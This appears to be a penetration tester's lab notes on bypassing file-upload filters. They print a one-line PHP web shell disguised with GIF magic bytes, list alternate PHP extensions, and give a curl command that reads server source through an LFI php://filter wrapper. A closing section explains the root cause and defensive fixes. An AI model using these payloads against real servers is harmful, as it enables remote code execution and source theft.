# File-Upload Restriction Bypass

An upload meant for images/docs, coerced into accepting and running server-side code.
~7 boxes. Reference: [PayloadsAllTheThings — Upload](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files).

## The bypasses I used

**Magic bytes** — prepend a real signature so content checks pass; the `.php` still runs:

```php
GIF89a
<?php system($_GET['c']); ?>          // also: \x89PNG  or  \xFF\xD8\xFF (JPEG)
```

**Alternate extensions** when `.php` is blocked: `.phtml`, `.php5`, `.phar`.

**Intercept & rewrite** the request in Burp to drop the shell into the real web root.

**Archive / `zip://`** — when the upload dir won't execute directly, package a shell in a
ZIP and reach it through an LFI with the `zip://` wrapper (see
[LFI/RFI](file-inclusion-lfi-rfi.md)).

## Do this first

Read the app's upload handler (via LFI + PHP filter) before firing — knowing exactly how it
renames/stores/scrubs the file turns guessing into a one-shot:

```bash
curl "http://$TARGET/index.php?file=php://filter/convert.base64-encode/resource=upload.php"
```

## Root cause & fix

Validation on client-controlled signals (extension, MIME, magic bytes) + an upload dir the
web server will execute.

**Fix (blue team):** validate by decoding/parsing server-side; store uploads outside the
web root on non-executable storage; randomise names + extension allow-list; disable script
execution in upload dirs; re-encode images.

*— boaz*
